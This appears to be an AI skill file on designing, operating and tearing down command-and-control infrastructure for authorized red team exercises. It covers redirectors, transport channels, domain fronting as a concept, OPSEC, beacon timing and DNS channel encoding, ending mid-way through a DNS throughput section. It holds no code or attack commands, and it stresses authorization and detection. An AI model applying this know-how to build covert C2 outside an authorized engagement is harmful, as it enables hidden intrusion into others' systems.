---
name: c2-infrastructure
description: Design, build, test, and tear down command-and-control infrastructure for authorized red team operations, covering redirectors, channel concepts, OPSEC, and detection validation.
---

# C2 Infrastructure

Build disposable, well-documented command-and-control infrastructure for an authorized operation so its traffic can be controlled, observed, and detected.

## Overview
**Level:** <kbd>Advanced</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

Command-and-control, or C2, is the channel through which an operator
tasking reaches an implant or agent running in a target environment
and through which results return.
In an authorized red team operation, C2 infrastructure is not a
single server.
It is a small system: endpoints, redirectors, transport profiles,
logging, access control, and a teardown plan, all built to be
disposable and all built to be observed by the defending team when
the exercise rules call for it.

> **The principle:** The purpose of building C2 in an engagement is to test detection, response, and control effectiveness under realistic conditions, not to create a permanent or hidden capability.

Good C2 work is therefore judged on four qualities:

- Control: the operator can task, pause, and stop activity reliably.
- Observability: every action is logged well enough to reconstruct
  the operation afterwards for the defenders.
- Containment: the channel reaches only the in-scope systems named
  in the authorization and no others.
- Disposability: every component can be torn down, revoked, and
  accounted for at the end of the operation.

This skill covers infrastructure design at the concept and
operations level: redirector patterns, transport and domain concepts
including domain fronting as a concept defenders must understand,
operational security, and detection.
It does not provide turnkey configurations for covert real-world
deployment, and it must only be used inside a recorded scope with
named systems, named operators, and an agreed detection plan.

## When to use

Use this skill when:

- An authorized red team operation needs a tasking channel to test
  endpoint and network detection.
- A purple team exercise needs known C2 traffic patterns so sensors
  and analysts can be validated against ground truth.
- An existing operation's infrastructure needs a review for OPSEC,
  logging gaps, or accidental out-of-scope exposure.
- A detection engineer needs a documented description of redirector
  and channel patterns to write or tune detections.
- An operation is ending and infrastructure must be inventoried,
  revoked, and torn down with evidence.
- A tabletop or design review needs to compare channel options for
  resilience, observability, and defensive visibility before any
  build is approved.

Do not use this skill when:

- There is no written authorization naming the operation, its
  targets, its operators, and its time window.
- The intent is to control systems the requester does not own or
  has no permission to test.
- The channel would route through, impersonate, or abuse a third
  party that has not agreed to be part of the exercise.
- The goal is to persist after an engagement ends or to hide
  activity from the team that authorized it.
- The request is to support criminal, extortion, or data-theft
  activity of any kind.

If the authorization cannot name the systems on both ends of the
channel, there is no channel to build.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Record target, scope, and permission BEFORE any active step. No domain registration, no server provisioning, no redirector build, and no agent configuration happens until the record is complete.

Record these fields in the engagement notes:

| Field | What to record |
|---|---|
| Operation | Engagement name and rules-of-engagement reference |
| Permission | Written authorization from the system and network owners |
| In-scope targets | Named hosts, ranges, accounts, and environments the agent may run on |
| Out-of-scope | Systems, networks, tenants, and third parties explicitly excluded |
| Operators | Named people allowed to task through the channel |
| Infrastructure owner | Who owns and pays for each server, domain, and certificate |
| Allowed transports | Named protocols and egress paths approved for the exercise |
| Data limits | What result data may return, its size, and its handling |
| Logging agreement | Who receives logs, how fast, and what defenders may see during the exercise |
| Time window | Start, end, and any quiet hours or freeze periods |
| Stop conditions | Detection escalation, instability, out-of-scope contact, or owner request |
| Teardown owner | Who revokes, deletes, and confirms each component at the end |
| Emergency contact | Person who can order an immediate halt at any hour |

Authorization rules:

- Infrastructure serves only the named operation; never share it
  with another engagement or a personal project.
- Never place an agent on a system that is not named in scope.
- Never borrow a real brand, domain, or service identity in a way
  that would deceive unrelated third parties outside the exercise.
- Keep operator access named and individual; no shared operator
  accounts.
- If an out-of-scope system contacts the infrastructure, log it,
  do not task it, and notify the engagement contact.
- Any change of transport, domain strategy, or target set is a
  scope change and needs a new approval entry.

## Workflow

```mermaid
flowchart TD
    A["1 · Define the exercise requirement"] --> B["2 · Design the channel on paper"] --> C["3 · Provision disposable infrastructure"] --> D["4 · Stand up the team server"] --> E["5 · Build redirectors"] --> F["6 · Configure the transport profile"] --> G["7 · Deploy the agent to in-scope test systems"] --> H["8 · Operate with discipline"] --> I["9 · Share ground truth for detection"] --> J["10 · Teardown and account"]
```

### Phase 1 - Define the exercise requirement

1. State what detection or response capability the C2 must test.
2. Name the target environment and its egress rules.
3. Decide the exercise model: announced, unannounced to analysts
   but known to owners, or purple team with live sharing.
4. Define success in detection terms, not only tasking terms.
5. Define the maximum traffic volume and tasking rate allowed.
6. Write the stop conditions before any design work.

Exit criteria: the requirement, exercise model, and stop conditions
are recorded and approved.

### Phase 2 - Design the channel on paper

1. Draw the path from operator to agent and back.
2. Mark every hop: operator station, team server, redirector,
   transport, egress point, and target.
3. Mark what each hop can see: full content, metadata only, or
   only a connection.
4. Mark where logs are produced and where they are sent.
5. Mark trust boundaries and third-party dependencies.
6. Review the drawing for out-of-scope or unapproved hops.

Exit criteria: a diagram exists that a defender could use to find
every component later.

### Phase 3 - Provision disposable infrastructure

1. Create accounts, servers, and domains under the infrastructure
   owner named in the scope record.
2. Use fresh components for the operation; do not reuse components
   from an unrelated engagement.
3. Record every asset in an inventory as it is created.
4. Apply baseline hardening and patching before any C2 software.
5. Restrict administrative access by named operator and key.
6. Enable system and authentication logging from the first boot.

Exit criteria: the inventory matches what was provisioned, with
nothing created off the record.

### Phase 4 - Stand up the team server

1. Install the chosen C2 framework in its server role.
2. Bind management access to the operator network only.
3. Create individual operator accounts with strong authentication.
4. Configure logging of tasking, results, and operator actions.
5. Set data retention to the agreed exercise limits.
6. Test start, stop, and backup of the server before any agent.

Exit criteria: the server can be operated, audited, and stopped
by a named operator without improvisation.

### Phase 5 - Build redirectors

1. Place a redirector between the transport endpoint and the team
   server so the server is not directly exposed to the target side.
2. Configure it to forward only the expected paths, methods, and
   host values for the exercise profile.
3. Send everything else to a harmless, recorded response.
4. Enable access logging on the redirector itself.
5. Test that the team server address does not appear in responses,
   errors, or certificates visible from the target side.
6. Record the forwarding rules in the inventory.

Exit criteria: only the designed profile reaches the team server,
and the redirector logs prove it.

### Phase 6 - Configure the transport profile

1. Choose the transport named in the authorization.
2. Define request timing, size, and content shape for the profile.
3. Keep timing and volume inside the agreed exercise limits.
4. Document the profile fully for the post-exercise detection pack.
5. Avoid profiles that imitate a specific real service in a way
   that would mislead third parties outside the exercise.
6. Test the profile in a lab segment before any in-scope target.

Exit criteria: the profile is documented, lab-tested, and matches
the approved transport list.

### Phase 7 - Deploy the agent to in-scope test systems

1. Confirm each target is named in scope, again, at deploy time.
2. Deploy first to a lab replica, then to the named target.
3. Verify the agent checks in, identifies itself uniquely, and can
   be tasked to perform a harmless marker action.
4. Verify the kill or stop instruction works before any real task.
5. Record agent identifiers against target identifiers.
6. Confirm no agent copy exists outside the named targets.

Exit criteria: every agent is accounted for and can be stopped.

### Phase 8 - Operate with discipline

1. Task only actions approved in the rules of engagement.
2. Keep an operator log that matches server logs.
3. Respect quiet hours, rate limits, and freeze periods.
4. Watch for out-of-scope check-ins or unexpected data volumes.
5. Pause on any stop condition and notify the contact.
6. Hold a daily reconciliation of inventory, agents, and logs.

Exit criteria: operations can be reconstructed from logs alone.

### Phase 9 - Share ground truth for detection

1. Deliver the agreed indicators and timeline to defenders at the
   agreed point in the exercise model.
2. Include domains, addresses, profile shape, and timing windows.
3. Note what defenders detected unaided and what they missed.
4. Separate detection gaps from logging gaps.
5. Agree the fixes to validate in a retest.

Exit criteria: defenders hold enough ground truth to write and
tune detections without guessing.

### Phase 10 - Teardown and account

1. Issue the stop instruction to every agent and confirm silence.
2. Remove agents from targets and verify removal with the owner.
3. Revoke operator accounts, keys, tokens, and certificates.
4. Shut down redirectors and the team server.
5. Release domains and addresses or retain them only as recorded.
6. Archive logs to the agreed location and delete working copies.
7. Close the inventory: every line marked destroyed or retained
   with a reason and an owner.

Exit criteria: an independent reviewer can confirm nothing from
the operation is still running, reachable, or credentialed.

## Techniques

### Infrastructure layering

| Layer | Role | What it should never do |
|---|---|---|
| Operator station | Where named operators work | Hold the only copy of logs or keys |
| Team server | Tasking, results, operator accounts, central logs | Expose its management interface to the target side |
| Redirector | Forward only the designed profile, hide the server | Forward arbitrary traffic or open relay behaviour |
| Transport endpoint | Domain, address, or service entry the agent contacts | Belong to an unrelated third party |
| Agent | Execute approved tasks on a named target and return results | Spread, persist beyond scope, or contact other systems |
| Log sink | Collect server, redirector, and system logs | Be writable or deletable by the channel it records |

### Redirector patterns

| Pattern | How it works at concept level | Strength | Detection surface |
|---|---|---|---|
| Simple forwarding proxy | One host forwards the profile to the team server | Simple, easy to log | Single point whose loss ends the channel |
| Web server reverse proxy | A normal web server proxies only matching paths | Blends with ordinary web logs, fine-grained rules | Rules mistakes can leak the backend or over-forward |
| Multiple redirectors, one per profile | Each transport or target group gets its own hop | Limits blast radius, clean per-group logs | More assets to inventory and tear down |
| Redirector chain | Traffic passes two hops before the server | Server location better separated | Latency, complexity, more logs to reconcile |
| Decoy content on non-profile paths | Non-matching requests receive ordinary recorded content | Reduces casual probing value | Content must be lawful, owned, and not impersonate others |

Redirector rules:

- Forward the minimum: named paths, methods, and host values only.
- Log on the redirector; a silent redirector is an audit failure.
- Test error paths; stack traces and default pages leak backends.
- Keep redirector and team server patching on the same schedule.
- A redirector is disposable; design it to be deleted, not defended.

### Transport and channel concepts

| Channel concept | Shape | Operational note | Defensive visibility |
|---|---|---|---|
| HTTPS polling | Agent periodically requests tasking over TLS | Simple, fits normal egress rules | Timing regularity and TLS metadata are visible |
| Long-lived web request patterns | Fewer, longer connections | Fewer timing events | Unusual connection lifetimes stand out |
| DNS-based channel | Data encoded in queries and responses | Very low bandwidth, high noise | DNS logging detects it readily; use only if explicitly approved |
| Approved cloud service channel | Uses a service the owner has approved for the exercise | Fits the environment's normal tooling | Service audit logs are strong ground truth |
| Email or file-based dead drop concept | Tasking left where the agent later reads it | Slow, asynchronous | Store and access logs expose the pattern |

Channel selection is a scope decision, not a preference.
The owner approves the transport because the owner carries the risk
of that traffic on their network.

### Domain concepts

| Concept | Meaning | Caution |
|---|---|---|
| Dedicated exercise domain | A domain registered for the operation and owned by it | Register under the infrastructure owner; record expiry and release |
| Aged or categorized domain discussion | Defenders consider age and category when trusting traffic | Do not misrepresent a domain's purpose to a third-party categorization service |
| Subdomain per profile | Different profiles use different subdomains | Each name is an indicator to hand to defenders |
| Domain fronting (concept) | A request's outer TLS name and inner host differ, so the visible destination appears to be a large front service while content routes elsewhere | Historically abused real platforms; many providers now block it. Discuss and detect it; do not build it on a third party that has not agreed, and treat it as out of scope unless explicitly authorized in writing |
| Fast-changing addresses (concept) | Endpoints change addresses frequently | A detection topic and an operations burden; complicates owner approval and logging |

Domain fronting deserves a plain statement for both sides:
operators must not route exercise traffic through a major platform
in a way that makes the traffic appear to belong to that platform
without that platform and the engagement owner both agreeing.
Defenders should know the concept because real adversaries have
used it, and because provider-side controls and TLS visibility
changes have reduced how well it works.

### OPSEC practices

| Practice | Why it matters |
|---|---|
| Separate operator, server, and target-side identities | One leak does not expose the whole operation |
| Individual operator accounts and keys | Actions can be attributed and revoked per person |
| No engagement data on personal devices or accounts | Keeps evidence and credentials inside the operation |
| Inventory every asset at creation | What is not inventoried is not torn down |
| Consistent naming and time zone in all logs | Reconciliation and detection timelines depend on it |
| Limit who knows unannounced timing to the approved list | Protects the exercise model the owners agreed |
| Review public exposure of each asset before use | Search engines, scanners, and certificate logs are public |
| Plan teardown at build time | Disposable design is an OPSEC and a safety property |

> [!WARNING]
> OPSEC in an authorized operation protects the exercise and the client's data. It is never a reason to hide activity from the owners who authorized it, from the agreed logging, or from post-exercise review.

### Resilience and failure handling

| Failure | Planned response |
|---|---|
| Redirector lost | Fail over only if designed and inventoried; otherwise pause |
| Team server failure | Stop tasking, preserve logs, restore from the recorded backup |
| Agent stops checking in | Record it, do not deploy extra agents to chase it without approval |
| Out-of-scope check-in | Do not task it, log it, notify the contact the same day |
| Suspected compromise of infrastructure by a real third party | Halt the operation, preserve evidence, hand over to the owner's incident process |
| Defender blocks the channel mid-exercise | Record as a detection result; do not silently switch transports |

## Tooling

> [!TIP]
> Use well-known tool categories and concept-level framework knowledge. Do not assume a specific local installation path; verify what the operation's own systems provide.

| Category | Examples of the kind of tool | Used for |
|---|---|---|
| Terminal and shell | A POSIX shell or PowerShell, core utilities | Provisioning steps, log review, inventory checks |
| Infrastructure automation | A configuration management or infrastructure-as-code tool | Repeatable, reviewable server and redirector builds |
| Web server / proxy | A mainstream web server in reverse-proxy role | Redirector forwarding rules and access logs |
| TLS tooling | A certificate client for a public CA, key and certificate utilities | Certificates for owned exercise domains |
| DNS tooling | Registrar console, zone editor, lookup utilities | Creating and later removing exercise records |
| C2 framework (server concept) | A maintained red team framework with operator accounts, tasking, and audit logs | Team server role in Phases 4 and 8 |
| C2 framework (agent concept) | The framework's agent for the target platform | Named-target check-in and approved tasking only |
| Alternative framework concepts | Open frameworks with modular listeners and transports | Comparing logging quality and transport fit in design reviews |
| Logging and SIEM | A log collector and the client's SIEM | Ground truth, detection tuning, timeline building |
| Network analysis | A packet capture and protocol analyzer | Verifying profile shape against its documentation |
| Asset inventory | A tracked list or ticket system owned by the operation | Creation-to-teardown accounting for every component |
| Secure communications | The client's approved channel for operator coordination | Keeping exercise discussion inside the operation |

Framework selection criteria:

| Criterion | Ask |
|---|---|
| Audit logging | Does it log operator, task, target, and time without extra work? |
| Access control | Does it support individual accounts and strong authentication? |
| Stop capability | Can an agent be paused or killed reliably and verifiably? |
| Transport fit | Does it support only transports the owner approved, cleanly? |
| Maintenance | Is it maintained, documented, and understood by the team? |
| Teardown | Can server, agents, and credentials be fully revoked? |

Tooling rules:

- Prefer a framework the team can explain to defenders afterwards.
- Never run a framework whose logging you have not tested.
- Patch infrastructure like production, because during the
  exercise it is reachable like production.
- Keep build scripts and configurations in the operation record so
  teardown and review do not depend on one operator's memory.

## Evidence & reporting

Report in the chain: Evidence -> Finding -> Path.

Evidence is the raw, checkable material:

- The signed scope record and any scope-change approvals.
- The asset inventory with creation and teardown timestamps.
- The channel diagram as built, not only as designed.
- Team server logs: operator, task, target, and result.
- Redirector access logs showing only the designed profile was
  forwarded.
- Agent inventory mapping agent identifiers to named targets.
- Defender detections with timestamps, as reported by the client.
- Teardown confirmations: revocations, deletions, and releases.

Finding states what the evidence proves, in bounded language:

- Which detection layers saw the channel, and how fast.
- Which layers missed it, and whether the cause was visibility,
  logic, or alert handling.
- Whether any out-of-scope contact occurred.
- Whether the channel stayed inside approved transports, rates,
  and time windows.
- What residual risk remains after teardown.

Path explains how the operation ran and how the gaps close:

- The route traffic took, hop by hop, matched to the diagram.
- The decisions that shaped it: transport choice, redirector
  pattern, profile design, and why each was approved.
- The defensive change for each gap: a log source to add, a rule
  to tune, an egress control to tighten, a proxy policy to change.
- The retest that would prove each fix.

Example finding shape:

```text
Evidence: Team server and redirector logs for the exercise window,
asset inventory [recorded], and defender alert timeline supplied
by the client.
Finding: The channel operated only against the named targets and
approved transport. Network detection alerted at [recorded time];
endpoint detection did not alert during the window. No
out-of-scope system was tasked.
Path: Traffic followed operator -> redirector -> team server as
diagrammed. The endpoint gap traces to a missing log source named
in the ground-truth pack; forwarding that source and enabling the
tuned rule closes the path, to be confirmed by retest.
```

Never report:

- A detection success without the timestamp and the alert source.
- A clean teardown without the closed inventory.
- An OPSEC claim that the logs cannot support.

## Defence notes

C2 detection is a layered problem; no single indicator holds.

| Layer | Signals worth collecting |
|---|---|
| DNS | Newly seen domains, rare domains for the environment, unusual query volume or length from one host |
| Proxy and egress | First-seen destinations, regular-interval polling, long sessions, mismatched host and content behaviour |
| TLS metadata | Unusual client fingerprints, rare certificate issuers for the destination type, name and host inconsistencies |
| Endpoint | Processes making network connections outside their normal set, unsigned or first-seen binaries with egress, persistence tied to a network process |
| Identity | Operator-like tasking patterns are not visible here, but unusual service accounts fetching tools or files are |
| Cloud audit | New storage, messaging, or function resources used as dead drops or relays |
| Timing analysis | Beacon-like regularity, even with jitter, over long windows |

Response and hardening ideas:

- Default-deny egress for servers that do not need the internet.
- Route workstation egress through a proxy that logs and can block
  first-seen destinations quickly.
- Alert on beacon regularity with long-window analytics, not only
  on known-bad indicators.
- Keep an allowlist process for approved remote-administration
  tooling so unauthorized channels stand out.
- Exercise the block path: a detection that cannot trigger a fast
  egress block is only a recording.
- Use red team ground truth to measure time-to-detect and
  time-to-contain, then retest after tuning.
- Hunt for the teardown artefacts too: orphaned domains, stale
  records, and forgotten redirectors are real-world residue.

Domain fronting, specifically, is best countered by provider-side
controls, consistent TLS and host inspection at approved egress
points, and an egress policy that does not treat a famous name as
automatic trust.

## Common mistakes

- Provisioning infrastructure before the scope record is signed.
- Forgetting to inventory an asset, then forgetting to tear it down.
- Exposing the team server directly instead of through a redirector.
- Forwarding all traffic at a redirector instead of only the profile.
- Shared operator accounts that make logs unattributable.
- Choosing a transport the network owner never approved.
- Imitating a real third-party service in a way that deceives people
  outside the exercise.
- Building on a third-party platform for fronting or relay without
  that platform's and the owner's written agreement.
- No tested stop instruction for the agent before real tasking.
- Treating OPSEC as a reason to keep secrets from the authorizing
  owners or the agreed logging.
- Letting result data exceed the agreed limits or handling rules.
- Declaring success when the agent checked in, while the actual
  exercise goal was detection that never happened.
- Switching transports mid-exercise after a block, without approval,
  instead of recording the block as a result.
- Leaving domains, records, certificates, or cloud resources alive
  after the report is filed.

## Deep dive: How to read the deep dives

The sections above give the operating skeleton: authorization,
workflow, and the minimum shape of a defensible exercise.
The deep dives that follow expand the technique surface that the
skeleton names but does not teach.
They are written for three readers at once:

- The operator who must build the channel inside a signed scope.
- The detection engineer who must find that same channel from
  logs alone.
- The reviewer who must decide, after the exercise, whether the
  channel stayed inside its authorization and what it proved.

Every deep dive therefore carries the same three threads:

- Build: what the component is, how it is configured with real,
  documented syntax, and what choices change its behaviour.
- Observe: what the component writes into logs, what a network
  sensor sees, and what ground truth the operator must hand over.
- Break: how the component fails, how it is detected, and what
  makes it burn.

Where a technique is dead, changed, or blocked by the platforms
it depended on, the deep dive says so in plain language and
explains what replaced it.
A dead technique is still worth teaching defenders, because old
reporting, old tooling, and old threat intelligence keep
circulating long after the platform change that killed it.
It is never worth building in a current exercise without
recording that the platform behaviour has changed.

A note on numbers.
Several deep dives contain arithmetic: DNS throughput, beacon
timing statistics, certificate lifetimes, and redirector latency.
The arithmetic is shown in full so a reviewer can recompute it.
Worked numbers use the assumptions stated next to them.
Change the assumption and the result changes; the method does
not.

## Deep dive: Channel taxonomy — a measurement model

A C2 channel is not a protocol name.
Two channels that both claim to be "HTTPS" can differ in every
property that matters to an operator and to a defender:

- How tasking is discovered: polling, long polling, push, or a
  shared rendezvous the agent reads on a schedule.
- How data is encoded: native protocol fields, an application
  payload, a file, or a side effect such as a record existing.
- Who initiates: the agent, the server, or a third service both
  sides already trust.
- What the network sees: full content, TLS metadata only, DNS
  names only, or only that a connection happened.
- What the endpoint sees: a process, a service, a scheduled
  task, a named pipe, or nothing resident at all.
- What survives a block: a single address, a domain, a service
  account, or a whole provider relationship.

Classify every proposed channel on the axes below before any
build is approved.
The classification is part of the scope record, because the
owner approves a measured channel, not a slogan.

### Axis 1 — Initiation and direction

| Model | Who starts the exchange | Consequence |
|---|---|---|
| Agent polls server | Agent, on a timer | Works through most egress rules; creates timing signal |
| Agent long-polls | Agent, then holds the request open | Fewer requests; long-lived connections stand out |
| Server pushes | Server, to a listening agent | Needs inbound reachability; rare inside enterprise egress |
| Peer relays | One agent relays for another | Hides which host egresses; creates internal lateral traffic |
| Rendezvous read | Agent reads a shared location | No direct agent-to-server connection; service logs are the record |
| Rendezvous write-back | Agent writes results to the same shared location | Full tasking loop with no direct session at all |

Direction matters for containment.
An agent-polling design can be contained by egress policy.
A peer-relay design must also be contained inside the network,
because one in-scope host becomes transport for another.
A rendezvous design must be contained by service permissions,
because the "server" is an account and a resource, not a host.

### Axis 2 — Bandwidth, latency, and burst shape

Record three numbers for every channel candidate:

- Sustained throughput: bytes per second the channel can move
  in steady state without violating the exercise rate limits.
- Tasking latency: worst-case time from an operator issuing a
  task to the agent learning that the task exists.
- Burst shape: whether results return as a steady trickle, a
  single large transfer, or a pattern tied to the task itself.

The three numbers trade against each other.
A five-minute poll interval gives low network noise and a
worst-case tasking latency of five minutes plus transfer time.
A DNS channel gives very low throughput no matter how it is
tuned, because the encoding substrate is small; the worked
arithmetic is in the DNS deep dive.
A cloud queue gives low latency and managed throughput, at the
price of a complete service-side audit trail.

Never quote a throughput number without its conditions:
message size, poll interval, encoding, and whether the number
is payload bytes or wire bytes.
Defenders measure wire bytes.
Operators feel payload bytes.
The report must state both when they differ materially.

### Axis 3 — Observability split

For each hop, record which of these the hop can observe:

| Observation level | Meaning | Typical holder |
|---|---|---|
| Full content | Sees tasking and results in clear form | Team server; a TLS-terminating proxy |
| Decrypted metadata | Sees sizes, timing, and inner headers | Enterprise TLS inspection point |
| Encrypted metadata | Sees SNI or destination, sizes, timing | Egress firewall, passive sensor |
| Name only | Sees that a name was resolved | DNS resolver and its logs |
| Existence only | Sees that a resource was read or written | Cloud service audit log |
| Nothing | No record is produced | A hop the design failed to instrument |

A channel whose design drawing shows a "nothing" hop inside the
operator's own infrastructure is an audit failure, not a feature.
A "nothing" hop on the target network is a detection gap the
exercise may legitimately be testing — but it must be drawn,
named, and approved as such.

### Axis 4 — Failure and burn behaviour

Ask four questions of every channel:

- What single block ends it: an address, a domain, a certificate,
  an account, a pipe name, a queue?
- What does the agent do when the channel fails: retry, back
  off, switch, or go silent?
- What does the failure look like in defender logs: an error
  spike, a silence, or a new destination?
- Is the fallback itself in scope, or would failing over be a
  scope change?

The workflow already forbids silently switching transports
after a block.
The taxonomy is where that rule gets its teeth: if the fallback
was not classified and approved here, it does not exist during
the operation.

### Channel comparison at a glance

The table below is a starting point for design review, not a
ranking.
Every cell must be re-measured for the actual environment.

| Channel | Typical tasking latency | Relative throughput | Strongest defender record | Single block that ends it |
|---|---|---|---|---|
| HTTPS polling | One poll interval | High | Proxy and TLS logs | Domain or egress rule |
| HTTPS long polling | Near-immediate while held | High | Connection-duration logs | Domain or proxy timeout policy |
| DNS via resolver | One poll interval plus resolver caching effects | Very low | Resolver query logs | Domain delegation or resolver policy |
| DNS over HTTPS | One poll interval | Low to moderate | DoH provider logs; endpoint process record | DoH endpoint policy |
| SMB named-pipe peer | Seconds inside the network | Moderate | Endpoint and internal network telemetry | Pipe, host, or segmentation rule |
| Custom TCP | Near-immediate | High | Flow records and firewall logs | Address and port rule |
| Custom UDP | Near-immediate, unreliable delivery | Moderate | Flow records; often sparse payload logs | Address and port rule |
| WebSocket | Near-immediate while open | High | Proxy upgrade and duration logs | Domain or proxy policy |
| ICMP | One poll interval | Very low | Often none by default — a known gap | ICMP egress rule |
| Cloud queue or storage | Seconds to one poll interval | Moderate to high | Service audit logs, complete | Account or resource policy |
| SaaS API | Seconds to one poll interval | Moderate | SaaS audit logs, complete | Account, token, or app policy |
| Dead-drop resolver | Hours to days | Low | Publication and fetch records | Removal of the drop content |

### Selecting a channel in an authorized exercise

Selection follows the exercise requirement, in this order:

1. What detection is being tested?
   Choose the channel that exercises that sensor honestly.
2. What egress does the owner actually allow?
   A channel the egress policy would never pass tests the
   policy, not the sensor; record which test is intended.
3. What ground truth can the operator hand over?
   Prefer the channel whose logs are most complete.
4. What is the teardown cost?
   Accounts, domains, and resources must all be closable.
5. What is the third-party exposure?
   Any channel that touches a service the owner does not control
   needs that service named in the scope record.

## Deep dive: HTTPS polling channels

HTTPS polling is the baseline channel against which the others
are measured, because it fits the egress shape most enterprise
networks already allow: an endpoint process making TLS
connections to port 443, on a schedule, carrying request and
response bodies that an inspecting proxy may or may not see.

### The polling loop, precisely

A polling agent repeats a cycle:

1. Wake at the scheduled time, adjusted by jitter.
2. Resolve the channel name, unless a cached answer is used.
3. Open a TLS connection, or reuse one if the design keeps it.
4. Send a check-in request that identifies the agent and asks
   for tasking.
5. Receive zero or more tasks, execute the approved ones, and
   collect results.
6. Return results in the same exchange or a follow-up request,
   depending on the profile.
7. Sleep until the next scheduled wake.

Each step writes evidence somewhere:

- Step 2 writes a resolver query.
- Step 3 writes a TLS handshake with a client fingerprint.
- Step 4 writes a proxy or server request log line.
- Steps 5 and 6 write team-server tasking records.
- Step 7 writes nothing, which is itself the timing signal.

A defender who holds only one of these records sees a fragment.
The ground-truth pack must let the defender join them: agent
identifier, source host, timestamps in one time zone, the
profile's URI and header shape, and the poll schedule as built.

### Check-in, tasking, and results: three shapes

Frameworks differ, but polling exchanges fall into three shapes.

Shape A — combined exchange.
The check-in request carries the agent identifier and any
pending results; the response carries new tasking.
Advantage: one request pair per cycle, minimal connection count.
Cost: request and response sizes correlate with activity, so a
busy agent looks different from an idle one on the wire.

Shape B — separate result upload.
The check-in is small and constant; results travel in a second
request when they exist.
Advantage: idle traffic is uniform and easy to document.
Cost: the second request is itself a signal that work happened,
and its timing follows task completion, not the poll schedule.

Shape C — staged download.
Tasking instructs the agent to fetch a larger object: a module,
a configuration, or a tool.
Advantage: large transfers use ordinary download mechanics.
Cost: the staged object is a high-value detection artefact —
first-seen URL, unusual content type for the host, and a file
written to disk by a network process.

Record which shape the exercise uses.
Detection expectations differ per shape, and a finding that does
not name the shape cannot be retested faithfully.

### Poll interval and the meaning of "low and slow"

"Low and slow" is a rate claim and must be made numerically:

- State the base interval in seconds.
- State the jitter as a percentage and its distribution, as
  built by the framework in use.
- State the maximum requests per agent per hour that the math
  implies.
- State the aggregate across all agents, because the defender
  sees the aggregate at the egress point.

Worked example, with assumptions stated.
Base interval 300 seconds, jitter 25 percent, uniform.
The realized interval falls between 225 and 375 seconds.
Expected requests per agent per hour: 3600 divided by 300,
which is 12, with the jitter changing spacing, not the mean.
Ten agents produce about 120 check-ins per hour at the egress
point, before retries.
If the exercise limit says 50 requests per hour in aggregate,
this design already violates it on paper — before any build.
That paper check is the point of writing the numbers down.

### Retries, failures, and backoff

A polling agent that cannot connect must do something, and
that something is observable:

- Immediate fixed retry creates a tight, regular error pattern
  at the firewall — often more visible than the channel itself.
- Exponential backoff reduces noise but extends the window in
  which the agent is unreachable and unkillable by tasking.
- A maximum retry count followed by silence protects the
  network and strands the agent; the inventory must record that
  this outcome is possible and accepted.
- A fallback destination is a second channel and needs its own
  approval, classification, and inventory lines.

Test the failure path in the lab with the same rigour as the
success path.
Most real detection wins against polling channels come from
failure behaviour — a blocked domain turning a quiet agent
into a metronome of denied connections — not from the steady
state.

### HTTPS polling: defender notes

- Long-window regularity analysis beats per-request inspection;
  see the beacon-timing deep dive for the statistics.
- A first-seen domain receiving uniform small requests at
  regular intervals from one host is a strong hunting lead even
  when every individual request looks ordinary.
- TLS inspection, where the owner operates it, turns metadata
  into content: URI, headers, and body sizes join the record.
- Without inspection, the join of DNS, TLS fingerprint, and
  timing still identifies the channel family.
- The operator's ground truth should include failed check-ins,
  not only successful ones; defenders need the full timeline.

### HTTPS polling: build checklist

- [ ] Poll interval, jitter, and aggregate rate computed on
      paper and checked against the exercise limits.
- [ ] Exchange shape (A, B, or C) named in the design record.
- [ ] Retry and backoff behaviour configured and lab-tested,
      including the blocked-domain case.
- [ ] Fallback, if any, separately approved and inventoried.
- [ ] Check-in identifier scheme documented so defender logs
      and team-server logs can be joined.
- [ ] Staged downloads, if any, listed as artefacts in the
      ground-truth pack.

## Deep dive: DNS channels — encoding, throughput, and latency

A DNS channel encodes data in DNS names and records.
The agent asks questions whose names carry encoded data; the
authoritative server for the channel domain answers with
records that carry encoded tasking.
The enterprise resolver in the middle is both the transport
and the witness: it forwards the questions and, if it logs,
records every one of them.

This channel is taught in depth for two reasons.
First, defenders meet it in real intrusions, most famously in
the SUNBURST campaign discussed in the case-study deep dive.
Second, its limits are mathematical, not matters of tuning.
An operator who understands the arithmetic will not promise
what DNS cannot deliver, and a defender who understands it can
size detection thresholds from first principles.

Use this channel in an exercise only when the scope record
names DNS explicitly.
Many owners approve "HTTPS egress" without intending to approve
a DNS data channel that bypasses their proxy entirely.

### The substrate: names, labels, and record types

Documented DNS limits that bound every DNS channel design:

- A fully qualified domain name is at most 255 octets on the
  wire, including label-length bytes and the root.
- A single label is at most 63 octets.
- Names are case-insensitive; resolvers may randomize case
  (so-called 0x20 randomization) to resist spoofing, which is
  why case-sensitive encodings do not survive transit.
- A TXT record's individual character-string is at most 255
  octets; a TXT record may carry several strings.
- Classic DNS over UDP was limited to 512-byte messages;
  EDNS(0) raises the advertised UDP buffer size, with 1232
  bytes a common safe value that avoids IP fragmentation, and
  larger answers risk truncation and retry over TCP.

Encodings that survive DNS transit:

| Encoding | Alphabet size | Bits per character | Notes |
|---|---|---|---|
| Hexadecimal | 16 | 4 | Case-insensitive; wasteful but robust |
| Base32 | 32 | 5 | Case-insensitive; the usual upstream choice; defined in RFC 4648 |
| Base64, adapted | 64 | 6 in theory | Case sensitivity breaks in transit; adapted alphabets lose efficiency and robustness |

The practical consequence: upstream data — agent to server,
carried in query names — is normally base32 or hex.
Downstream data — server to agent, carried in record payloads —
can use richer encodings inside TXT or other record bodies,
because record data is not a name and is not case-folded.

### Record types used as carriers

| Record type | Direction it suits | Why | Cost |
|---|---|---|---|
| A | Downstream, tiny | Answer is a 32-bit address; can carry flags or sequence values | Four bytes per answer is a hard ceiling |
| AAAA | Downstream, small | Answer is 128 bits | Sixteen bytes per answer; still small |
| TXT | Downstream, bulk | Largest ordinary payload per answer | TXT queries from endpoints are uncommon in many environments and attract analytics |
| CNAME | Downstream, indirection | Answer is a name; can chain the agent to a next name | Adds resolution steps and log lines |
| MX | Downstream, small | Answer carries preference plus a name | Unusual from workstations; highly visible |
| NULL | Either, historical | Carried arbitrary data in older practice | Widely blocked, filtered, or logged as anomalous; treat as legacy |
| SRV | Downstream, structured | Priority, weight, port, target fields | Rare from endpoints; stands out |

Upstream is almost always the query name itself, regardless of
the record type being asked for.
The query type is then chosen for the downstream answer the
agent wants, not for the upstream data it sends.

### Upstream throughput: worked arithmetic

Assumptions, stated so they can be challenged:

